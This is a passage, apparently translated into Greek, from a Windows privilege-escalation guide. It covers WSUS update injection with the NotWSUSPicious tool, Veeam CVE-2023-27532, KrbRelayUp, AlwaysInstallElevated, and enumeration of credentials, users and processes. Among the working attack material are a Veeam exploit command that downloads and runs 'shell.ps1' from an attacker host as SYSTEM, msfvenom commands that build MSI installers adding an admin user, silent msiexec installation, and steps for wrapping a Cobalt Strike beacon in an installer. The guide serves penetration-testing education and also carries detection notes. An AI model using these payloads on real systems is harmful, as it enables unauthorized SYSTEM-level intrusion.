Η κλήση του `spDeployUpdate` κάνει το WSUS να ανακτήσει το καταχωρισμένο περιεχόμενο. Η προέλευση πρέπει να ικανοποιεί τις απαιτήσεις HTTP του BITS: δεν αρκεί να είναι προσβάσιμη μια URL, καθώς η μεταφορά χρησιμοποιεί αρχική ροή `HEAD`/`GET` και αιτήματα εύρους byte. Ένας διακομιστής χωρίς υποστήριξη Range προκαλεί συμβάν συγχρονισμού WSUS `EventId=364`, το οποίο αναφέρει ότι το BITS απαιτεί την κεφαλίδα πρωτοκόλλου Range.<sup>[[39]](#references)</sup>

Το PoC της έρευνας [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) δημιουργεί τα SQL που απαιτούνται για την αλυσίδα εισαγωγής/τμημάτων/URL/ομάδας/ανάπτυξης, περιλαμβάνει τροποποιημένο πελάτη MSSQL για την εκτέλεσή τους και παρέχει το `BitsWebServer.py` για τη σταδιοποίηση περιεχομένου. Μια ελάχιστη κλήση σε εξουσιοδοτημένο εργαστήριο είναι:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Μη επιτηρούμενη εκτέλεση και επιμονή μέσω επαναλήψεων

Η αλληλεπίδραση στην πλευρά του πελάτη εξαρτάται από την πολιτική. Η `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, η επιλογή `4 - Auto download and schedule install`, κάνει λήψη και εγκαθιστά μια εγκεκριμένη ενημέρωση σύμφωνα με το διαμορφωμένο πρόγραμμα, χωρίς ο χρήστης να χρειάζεται να την επιλέξει χειροκίνητα. Στις δοκιμές, ένα φορτίο του οποίου η ενημέρωση παρέμενε σε κατάσταση αποτυχίας/μη ολοκλήρωσης προσφερόταν ξανά αμέσως μετά την έξοδο της διεργασίας επανάκλησης, επομένως η συμπεριφορά επανάληψης μπορεί να εξελιχθεί σε επιμονή μέσω επαναλαμβανόμενης εκτέλεσης· αυτό προκαλεί θόρυβο, επειδή ο πελάτης εμφανίζει κατάσταση αποτυχίας ενημέρωσης.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Σημεία εντοπισμού και ενίσχυσης της ασφάλειας

Χρήσιμα σημεία εντοπισμού στην πλευρά του διακομιστή και του πελάτη σε αυτή την αλυσίδα είναι τα εξής:<sup>[[39]](#references)</sup>

- Ελέγξτε τις εκτελέσεις στο `SUSDB` των `spCreateTargetGroup`, `spSetBatchURL` και `spDeployUpdate`· διερευνήστε νέες ομάδες στόχευσης, προελεύσεις εξωτερικού περιεχομένου, ωφέλιμα φορτία ενημερώσεων `.txt`/`.esd` και αναπτύξεις που πραγματοποιούνται από μη αναμενόμενους χρήστες/λογαριασμούς (ιδίως λογαριασμούς που δεν είναι λογαριασμοί υπολογιστή).
- Εξετάστε το `C:\Program Files\Update Services\LogFiles` για τα `ContentSyncAgent`, `FileVerified`, το ανορθόγραφο `FileVerficationFailed` και το `EventId=364`· συσχετίστε την επαλήθευση με την επέκταση του φορτίου και την υπογραφή περιεχομένου, αντί να εμπιστεύεστε την κατάληξη.
- Αναζητήστε επανειλημμένες αποτυχίες/επαναλήψεις εγκατάστασης του Windows Update, καθώς και εκτέλεση PE ή μη αναμενόμενη δραστηριότητα θυγατρικών διεργασιών/δικτύου από περιεχόμενο με ονόματα `.txt` ή `.esd`.
- Απαιτήστε Extended Protection for Authentication στην υπηρεσία βάσης δεδομένων όπου υποστηρίζεται και περιορίστε την πρόσβαση δικτύου στη βάση δεδομένων στον διακομιστή WSUS και σε εξουσιοδοτημένα διοικητικά συστήματα. Περιορίστε στο ελάχιστο και ελέγχετε τα δικαιώματα `EXECUTE` στις διαδικασίες προσαρμοσμένων ενημερώσεων.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Εργαλεία αυτόματης ενημέρωσης τρίτων και IPC πρακτόρων (τοπική κλιμάκωση προνομίων)

Πολλοί εταιρικοί πράκτορες εκθέτουν μια επιφάνεια IPC στο localhost και ένα προνομιακό κανάλι ενημερώσεων. Αν η εγγραφή μπορεί να εξαναγκαστεί να κατευθυνθεί σε διακομιστή του εισβολέα και το πρόγραμμα ενημέρωσης εμπιστεύεται μια κακόβουλη ριζική αρχή έκδοσης πιστοποιητικών ή εφαρμόζει αδύναμους ελέγχους υπογραφής, ένας τοπικός χρήστης μπορεί να παραδώσει ένα κακόβουλο MSI, το οποίο εγκαθιστά η υπηρεσία SYSTEM. Δείτε εδώ μια γενικευμένη τεχνική (βασισμένη στην αλυσίδα stAgentSvc του Netskope – CVE-2025-0309):


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM μέσω TCP 9401)

Η αρχική περιγραφή και σημείωση αναγνώρισης, ειδικές για την έκδοση, ήταν:

Το Veeam B&R < `11.0.1.1261` εκθέτει μια υπηρεσία localhost στη **TCP/9401** που επεξεργάζεται μηνύματα ελεγχόμενα από τον εισβολέα, επιτρέποντας την εκτέλεση αυθαίρετων εντολών ως **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Αναγνώριση**: επιβεβαιώστε τη θύρα ακρόασης και την έκδοση, π.χ. `netstat -ano | findstr 9401` και `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

Το Veeam Backup & Replication και το Cloud Connect χρησιμοποιούν μια βασική υπηρεσία δημιουργίας αντιγράφων ασφαλείας στη **TCP/9401 από προεπιλογή**. Η [συμβουλευτική ανακοίνωση της Veeam](https://www.veeam.com/kb4424) περιγράφει μη αυθεντικοποιημένη αποκάλυψη κρυπτογραφημένων διαπιστευτηρίων της βάσης δεδομένων ρυθμίσεων εντός της περιμέτρου του δικτύου αντιγράφων ασφαλείας· ένα ξεχωριστό δημόσιο PoC επιδεικνύει μια διαδρομή εκτέλεσης εντολών ως **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup> Η υπηρεσία ενδέχεται να δεσμεύει διευθύνσεις πέρα από το localhost, επομένως ελέγξτε την πραγματική διεύθυνση και το PID της.

- **Αναγνώριση**: επιβεβαιώστε ότι η TCP/9401 ανήκει στο `Veeam.Backup.Service.exe` και, στη συνέχεια, ελέγξτε τα μεταδεδομένα του εγκατεστημένου προϊόντος και των ενημερώσεων κώδικα. Τα `netstat -ano | findstr 9401` και `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` είναι ενδείξεις, όχι πλήρης έλεγχος ενημερώσεων.
- **Ελάχιστες διορθωμένες εκδόσεις**: Η Veeam αναφέρει τις **11a build 11.0.1.1261 P20230227** και **12 build 12.0.0.1420 P20230223** ως τις πρώτες διορθωμένες εκδόσεις· οι παλαιότερες εκδόσεις επηρεάζονται. Μια τετραμερής έκδοση αρχείου από μόνη της δεν μπορεί να διακρίνει μια μη διορθωμένη βασική έκδοση από μια μεταγενέστερη ενημέρωση κώδικα με τους ίδιους αριθμούς έκδοσης. Επαληθεύστε το αναγνωριστικό της ενημέρωσης κώδικα στο [ιστορικό εκδόσεων του προμηθευτή](https://www.veeam.com/kb2680) πριν θεωρήσετε διορθωμένη μια οριακή έκδοση.
- **Εκμετάλλευση**: τοποθετήστε ένα PoC, όπως το `VeeamHax.exe`, μαζί με τα απαιτούμενα DLL του Veeam στον ίδιο κατάλογο και, στη συνέχεια, ενεργοποιήστε ένα payload SYSTEM μέσω της τοπικής υποδοχής:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Η υπηρεσία εκτελεί την εντολή ως SYSTEM.

Το αναφερόμενο PoC επιδεικνύει εκτέλεση εντολών ως SYSTEM όταν πληρούνται οι πρόσθετες προϋποθέσεις του· η συμβουλευτική ανακοίνωση του προμηθευτή περιγράφει το ζήτημα αποκάλυψης διαπιστευτηρίων.

## KrbRelayUp

Η αρχική περιγραφή του προεπιλεγμένου περιβάλλοντος ήταν:

Υπάρχει μια ευπάθεια **τοπικής κλιμάκωσης προνομίων** σε περιβάλλοντα **τομέα** των Windows, υπό συγκεκριμένες συνθήκες. Σε αυτές τις συνθήκες περιλαμβάνονται περιβάλλοντα όπου **δεν επιβάλλεται η υπογραφή LDAP,** οι χρήστες έχουν δικαιώματα που τους επιτρέπουν να διαμορφώνουν την **Αντιπροσώπευση με Περιορισμό βάσει Πόρων (RBCD),** και οι χρήστες μπορούν να δημιουργούν υπολογιστές στον τομέα. Είναι σημαντικό να σημειωθεί ότι αυτές οι **προϋποθέσεις** πληρούνται με τις **προεπιλεγμένες ρυθμίσεις**.

Μια τοπική αναμετάδοση Kerberos μπορεί να μετατρέψει μια σύνδεση χρήστη με χαμηλότερα προνόμια σε εγγραφή καταλόγου με αυξημένα προνόμια, όταν ένας κατάλληλος διακομιστής COM πραγματοποιεί αυθεντικοποίηση και η αναμεταδιδόμενη ταυτότητα έχει δικαιώματα στο αντικείμενο-στόχο. Η τεκμηρίωση του [KrbRelay](https://github.com/cube0x0/KrbRelay) περιγράφει εγγραφές LDAP τόσο για RBCD όσο και για `msDS-KeyCredentialLink` (διαπιστευτήρια σκιάς)· το KrbRelayUp αυτοματοποιεί ορισμένες από αυτές τις διαδρομές. Μια αλυσίδα RBCD απαιτεί τα κατάλληλα δικαιώματα αντιπροσώπευσης και στο αντικείμενο-στόχο, ενώ μια αλυσίδα διαπιστευτηρίων σκιάς απαιτεί δικαιώματα εγγραφής κλειδιών διαπιστευτηρίων και έναν KDC που υποστηρίζει τη διαδρομή ελέγχου ταυτότητας με πιστοποιητικό. Καμία από τις δύο διαδρομές δεν προκύπτει απλώς από τη συμμετοχή στον τομέα.

Ελέγξτε την πολιτική του πραγματικού DC για την [υπογραφή LDAP](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) και τη [δέσμευση καναλιού LDAPS](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding), τη λίστα ACL του αντικειμένου για την αναμεταδιδόμενη ταυτότητα, καθώς και τα επίπεδα αυθεντικοποίησης και πλαστοπροσωπίας της επιλεγμένης κλάσης COM. Ο τύπος σύνδεσης και το πλαίσιο διαπιστευτηρίων του καλούντος έχουν σημασία: μια περίοδος λειτουργίας WinRM μπορεί να συμπεριφέρεται διαφορετικά από μια διαδραστική σύνδεση ή μια σύνδεση με νέα διαπιστευτήρια. Η δρομολόγηση μέσω Firewall/OXID και οι εγκατεστημένες ενημερώσεις μπορούν επίσης να αλλάξουν το αποτέλεσμα. Αντιμετωπίστε μια επιτρεπτική πολιτική ή ένα ACL που ταιριάζει ως υποψήφιο για έλεγχο· η παθητική απαρίθμηση δεν πρέπει να ενεργοποιεί εξαναγκασμό COM, έλεγχο ταυτότητας μέσω αναμετάδοσης ή εγγραφές στον κατάλογο. Ένα σκιώδες διαπιστευτήριο λογαριασμού υπολογιστή μπορεί να οδηγήσει σε ένα ticket υπολογιστή και, μόνο αν αυτός ο λογαριασμός διαθέτει τα απαιτούμενα δικαιώματα αναπαραγωγής καταλόγου, σε μια ξεχωριστή διαδρομή DCSync.

Βρείτε το **exploit στο** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Για περισσότερες πληροφορίες σχετικά με τη ροή της επίθεσης, δείτε [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>

## AlwaysInstallElevated

**Εάν** αυτές οι 2 εγγραφές είναι **ενεργοποιημένες** (η τιμή είναι **0x1**), τότε οι χρήστες με οποιοδήποτε επίπεδο προνομίων μπορούν να **εγκαταστήσουν** (να εκτελέσουν) αρχεία `*.msi` ως NT AUTHORITY\\**SYSTEM**.

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Payloads του Metasploit

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Αν έχετε μια περίοδο λειτουργίας meterpreter, μπορείτε να αυτοματοποιήσετε αυτήν την τεχνική χρησιμοποιώντας την ενότητα **`exploit/windows/local/always_install_elevated`**

### PowerUP

Χρησιμοποιήστε την εντολή `Write-UserAddMSI` από το power-up για να δημιουργήσετε στον τρέχοντα κατάλογο ένα δυαδικό αρχείο MSI των Windows για κλιμάκωση προνομίων. Αυτό το σενάριο δημιουργεί ένα προμεταγλωττισμένο πρόγραμμα εγκατάστασης MSI που ζητά την προσθήκη χρήστη/ομάδας (οπότε θα χρειαστείτε πρόσβαση μέσω GIU):

```
Write-UserAddMSI
```

Απλώς εκτελέστε το δυαδικό αρχείο που δημιουργήθηκε για να κλιμακώσετε τα προνόμια.

### <span class="translation-source-anchor" id="msi-wrapper"></span>Περιτύλιγμα MSI

Διαβάστε αυτό το σεμινάριο για να μάθετε πώς να δημιουργήσετε ένα MSI wrapper χρησιμοποιώντας αυτό το εργαλείο. Σημειώστε ότι μπορείτε να τυλίξετε ένα αρχείο «**.bat**» αν **απλώς** θέλετε να **εκτελέσετε** **γραμμές εντολών**.


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>Δημιουργία MSI με WIX


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Δημιουργία MSI με Visual Studio

- **Δημιουργήστε** με Cobalt Strike ή Metasploit ένα **νέο payload TCP σε EXE για Windows** στο `C:\privesc\beacon.exe`
- Ανοίξτε το **Visual Studio**, επιλέξτε **Δημιουργία νέου έργου** και πληκτρολογήστε «installer» στο πλαίσιο αναζήτησης. Επιλέξτε το έργο **Οδηγός εγκατάστασης** και κάντε κλικ στο **Επόμενο**.
- Δώστε στο έργο ένα όνομα, όπως **AlwaysPrivesc**, χρησιμοποιήστε το **`C:\privesc`** ως θέση, επιλέξτε **τοποθέτηση της λύσης και του έργου στον ίδιο κατάλογο** και κάντε κλικ στο **Δημιουργία**.
- Συνεχίστε να κάνετε κλικ στο **Next** μέχρι να φτάσετε στο βήμα 3 από τα 4 (επιλογή αρχείων για συμπερίληψη). Κάντε κλικ στο **Add** και επιλέξτε το payload Beacon που μόλις δημιουργήσατε. Έπειτα κάντε κλικ στο **Finish**.
- Επισημάνετε το έργο **AlwaysPrivesc** στην **Solution Explorer** και, στις **Properties**, αλλάξτε το **TargetPlatform** από **x86** σε **x64**.
  - Υπάρχουν και άλλες ιδιότητες που μπορείτε να αλλάξετε, όπως οι **Συντάκτης** και **Κατασκευαστής** , οι οποίες μπορούν να κάνουν την εγκατεστημένη εφαρμογή να φαίνεται πιο νόμιμη.
- Κάντε δεξί κλικ στο έργο και επιλέξτε **Προβολή > Προσαρμοσμένες ενέργειες**.
- Κάντε δεξί κλικ στο **Εγκατάσταση** και επιλέξτε **Προσθήκη προσαρμοσμένης ενέργειας**.
- Κάντε διπλό κλικ στο **Φάκελος εφαρμογής**, επιλέξτε το αρχείο **beacon.exe** και κάντε κλικ στο **OK**. Έτσι διασφαλίζεται ότι το ωφέλιμο φορτίο του beacon θα εκτελείται μόλις ξεκινήσει το πρόγραμμα εγκατάστασης.
- Στην ενότητα **Ιδιότητες προσαρμοσμένης ενέργειας**, αλλάξτε την τιμή **Run64Bit** σε **True**.
- Τέλος, **δημιουργήστε το**.
  - Αν εμφανιστεί η προειδοποίηση `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'`, βεβαιωθείτε ότι έχετε ορίσει την πλατφόρμα σε x64.

### <span class="translation-source-anchor" id="msi-installation"></span>Εγκατάσταση MSI

Για να εκτελέσετε την **εγκατάσταση** του κακόβουλου αρχείου `.msi` στο **παρασκήνιο:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Για να εκμεταλλευτείτε αυτήν την ευπάθεια, μπορείτε να χρησιμοποιήσετε: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Προγράμματα προστασίας από ιούς και ανιχνευτές

### <span class="translation-source-anchor" id="audit-settings"></span>Ρυθμίσεις ελέγχου

Αυτές οι ρυθμίσεις καθορίζουν τι **καταγράφεται**, γι’ αυτό πρέπει να δώσετε προσοχή.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Το Windows Event Forwarding είναι χρήσιμο για να γνωρίζετε πού αποστέλλονται τα αρχεία καταγραφής.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

Το **LAPS** έχει σχεδιαστεί για τη **διαχείριση των κωδικών πρόσβασης των τοπικών διαχειριστών**, διασφαλίζοντας ότι κάθε κωδικός πρόσβασης είναι **μοναδικός, τυχαίος και ενημερώνεται τακτικά** στους υπολογιστές που είναι συνδεδεμένοι σε έναν τομέα. Αυτοί οι κωδικοί πρόσβασης αποθηκεύονται με ασφάλεια στην υπηρεσία καταλόγου Active Directory και είναι προσβάσιμοι μόνο από χρήστες στους οποίους έχουν εκχωρηθεί επαρκή δικαιώματα μέσω ACL, ώστε να μπορούν να προβάλλουν τους κωδικούς πρόσβασης των τοπικών διαχειριστών, εφόσον είναι εξουσιοδοτημένοι.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Αν είναι ενεργό, **οι κωδικοί πρόσβασης αποθηκεύονται σε μορφή απλού κειμένου στο LSASS** (Local Security Authority Subsystem Service).\
[**Περισσότερες πληροφορίες για το WDigest σε αυτήν τη σελίδα**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>Προστασία LSA

Από τα **Windows 8.1**, η Microsoft εισήγαγε ενισχυμένη προστασία για την Τοπική Αρχή Ασφαλείας (LSA), ώστε να **αποκλείει** προσπάθειες μη έμπιστων διεργασιών να **διαβάσουν τη μνήμη της** ή να εισαγάγουν κώδικα, ενισχύοντας περαιτέρω την ασφάλεια του συστήματος.\
[**Περισσότερες πληροφορίες για την προστασία LSA εδώ**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Φρουρά διαπιστευτηρίων

Το **Credential Guard** παρουσιάστηκε στα **Windows 10**. Σκοπός του είναι να προστατεύει τα διαπιστευτήρια που είναι αποθηκευμένα σε μια συσκευή από απειλές όπως οι επιθέσεις pass-the-hash. [**Περισσότερες πληροφορίες σχετικά με το Credential Guard θα βρείτε εδώ.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Αποθηκευμένα διαπιστευτήρια

Τα **διαπιστευτήρια τομέα** πιστοποιούνται από την **Τοπική Αρχή Ασφαλείας** (LSA) και χρησιμοποιούνται από στοιχεία του λειτουργικού συστήματος. Όταν τα δεδομένα σύνδεσης ενός χρήστη πιστοποιούνται από ένα καταχωρισμένο πακέτο ασφαλείας, συνήθως δημιουργούνται διαπιστευτήρια τομέα για τον χρήστη.\
[**Περισσότερες πληροφορίες σχετικά με τα αποθηκευμένα διαπιστευτήρια θα βρείτε εδώ**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Χρήστες και ομάδες

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Απαρίθμηση χρηστών και ομάδων

Θα πρέπει να ελέγξετε αν κάποια από τις ομάδες στις οποίες ανήκετε διαθέτει ενδιαφέροντα δικαιώματα

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Προνομιούχες ομάδες

Αν **ανήκετε σε κάποια προνομιούχα ομάδα, ενδέχεται να μπορείτε να κλιμακώσετε τα προνόμιά σας**. Μάθετε εδώ για τις προνομιούχες ομάδες και πώς μπορείτε να τις εκμεταλλευτείτε για να κλιμακώσετε τα προνόμιά σας:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Χειραγώγηση διακριτικού πρόσβασης

**Μάθετε περισσότερα** για το τι είναι ένα **διακριτικό πρόσβασης** σε αυτήν τη σελίδα: [**Διακριτικά πρόσβασης των Windows**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
Επισκεφτείτε την ακόλουθη σελίδα για να **μάθετε για ενδιαφέροντα διακριτικά πρόσβασης** και πώς να τα εκμεταλλευτείτε:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Συνδεδεμένοι χρήστες / Συνεδρίες

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Αρχικοί φάκελοι

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Πολιτική κωδικών πρόσβασης

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Λήψη περιεχομένου από το πρόχειρο

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Εκτελούμενες διεργασίες

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Δικαιώματα αρχείων και φακέλων

Αρχικά, κατά την καταγραφή των διεργασιών, **ελέγξτε αν υπάρχουν κωδικοί πρόσβασης στη γραμμή εντολών της διεργασίας**.\
Ελέγξτε αν μπορείτε να **αντικαταστήσετε κάποιο εκτελούμενο δυαδικό αρχείο** ή αν έχετε δικαιώματα εγγραφής στον φάκελο του δυαδικού αρχείου, ώστε να εκμεταλλευτείτε πιθανές [**επιθέσεις DLL Hijacking**](dll-hijacking/index.html):

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Να ελέγχετε πάντα αν εκτελούνται [**προγράμματα εντοπισμού σφαλμάτων electron/cef/chromium**· θα μπορούσατε να τα εκμεταλλευτείτε για να κλιμακώσετε τα προνόμιά σας](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md).

Ένας ακροατής προγράμματος εντοπισμού σφαλμάτων μπορεί να είναι βραχύβιος, επομένως η απουσία του από ένα στιγμιότυπο παθητικής σάρωσης θυρών δεν αποδεικνύει ότι δεν ήταν ποτέ εκτεθειμένος. Συσχετίστε κάθε ακροατή που παρατηρείτε με το PID του, τον κάτοχο της διεργασίας και τη δυνατότητα πρόσβασης σε αυτόν από χρήστη με χαμηλότερα προνόμια· το όνομα μιας εφαρμογής ή μια σημαία εντοπισμού σφαλμάτων από μόνα τους δεν αποδεικνύουν την εκτέλεση κώδικα μεταξύ χρηστών. Διατηρήστε την τακτική απαρίθμηση παθητική, αντί να στέλνετε εντολές εντοπισμού σφαλμάτων.

**Έλεγχος δικαιωμάτων των εκτελέσιμων αρχείων των διεργασιών**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**Έλεγχος δικαιωμάτων των φακέλων των εκτελέσιμων αρχείων των διεργασιών (**[**Παραβίαση DLL**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Κατάλογοι δυναμικών προεπεξεργαστών του Snort

Το Snort 2 μπορεί να φορτώνει κοινόχρηστες βιβλιοθήκες από έναν κατάλογο `dynamicpreprocessor directory` που δηλώνεται στη διαμόρφωση η οποία επιλέγεται με το `snort.exe -c <config>`. Για μια προγραμματισμένη εργασία ή υπηρεσία που εκτελεί το Snort με διαφορετικό λογαριασμό, ελέγξτε τη συγκεκριμένη διαμόρφωση και τις ACL του δηλωμένου καταλόγου λειτουργικών μονάδων. Αν το διακριτικό πρόσβασής σας επιτρέπει τη δημιουργία αρχείων εκεί, η διαδρομή είναι υποψήφια για έλεγχο ως προς την εκτέλεση κώδικα την επόμενη φορά που η εργασία ή η υπηρεσία θα φορτώσει λειτουργικές μονάδες. Επαληθεύστε τα πραγματικά δικαιώματα του λογαριασμού εκτέλεσης, την ενεργή διαμόρφωση, τη συμβατότητα των λειτουργικών μονάδων και τυχόν περιορισμούς άρνησης πρόσβασης ή κοινής χρήσης· ένας εγγράψιμος κατάλογος από μόνος του δεν αποδεικνύει κλιμάκωση προνομίων. Η [τεκμηρίωση του δυναμικού προεπεξεργαστή του Snort](https://www.snort.org/documents/dpx-readme) περιγράφει τη φόρτωση λειτουργικών μονάδων κατά την εκτέλεση.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Προνομιούχα υπηρεσία ιστού με εγγράψιμο ριζικό κατάλογο εγγράφων

Σε μια εγκατάσταση Apache σε Windows, συγκρίνετε τη διαδρομή του εκτελέσιμου αρχείου της υπηρεσίας και τον λογαριασμό εκτέλεσής της με το `DocumentRoot` στο ενεργό `httpd.conf`. Σε μια τυπική διάταξη XAMPP, ελέγξτε το `C:\xampp\apache\conf\httpd.conf` και τις ACL του ριζικού καταλόγου εγγράφων που έχει διαμορφωθεί, συνήθως του `C:\xampp\htdocs`. Αν ένας χρήστης με λιγότερα προνόμια μπορεί να δημιουργεί αρχεία σε αυτόν τον ριζικό κατάλογο ενώ το Apache εκτελείται ως `LocalSystem`, η εκτέλεση κώδικα από την πλευρά του διακομιστή ενδέχεται να υπερβεί το όριο προνομίων του κεντρικού υπολογιστή. Επιβεβαιώστε ότι η υπηρεσία εκτελείται, ότι εξυπηρετείται η ακριβής διαδρομή και ότι ένας χειριστής από την πλευρά του διακομιστή επεξεργάζεται τον τύπο αρχείου· ένας εγγράψιμος ριζικός κατάλογος αποδεικνύει μόνο τη δυνατότητα δημιουργίας αρχείων. Ελέγξτε τις ACL χωρίς να γράψετε δοκιμαστικό αρχείο:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

Σε μια τυπική εγκατάσταση WAMP, η υπηρεσία μπορεί να δείχνει σε μια διαδρομή `C:\wamp64\bin\apache\apache*\bin\httpd.exe` με έκδοση στο όνομα (ή σε `C:\wamp\...` για διάταξη 32 bit), με τη διαμόρφωση σε γειτονικό κατάλογο, στο `conf\httpd.conf`, και προεπιλεγμένο ριζικό κατάλογο το `C:\wamp64\www` ή το `C:\wamp\www`. Ελέγξτε μαζί την ακριβή διαδρομή του εκτελέσιμου αρχείου της υπηρεσίας, την ταυτότητα εκτέλεσής της, το ενεργό `DocumentRoot` (συμπεριλαμβανομένης της επέκτασης του `${INSTALL_DIR}` και των παρακάμψεων εικονικών κεντρικών υπολογιστών) και τις ACL του ριζικού καταλόγου. Ένας εγγράψιμος κατάλογος WAMP δεν αποδεικνύει ότι το Apache εκτελείται ως `SYSTEM` ή εκτελεί το υποβληθέν αρχείο. Η [τεκμηρίωση του Apache εξηγεί πώς μια υπηρεσία Windows επιλέγει τη διαμόρφωσή της](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

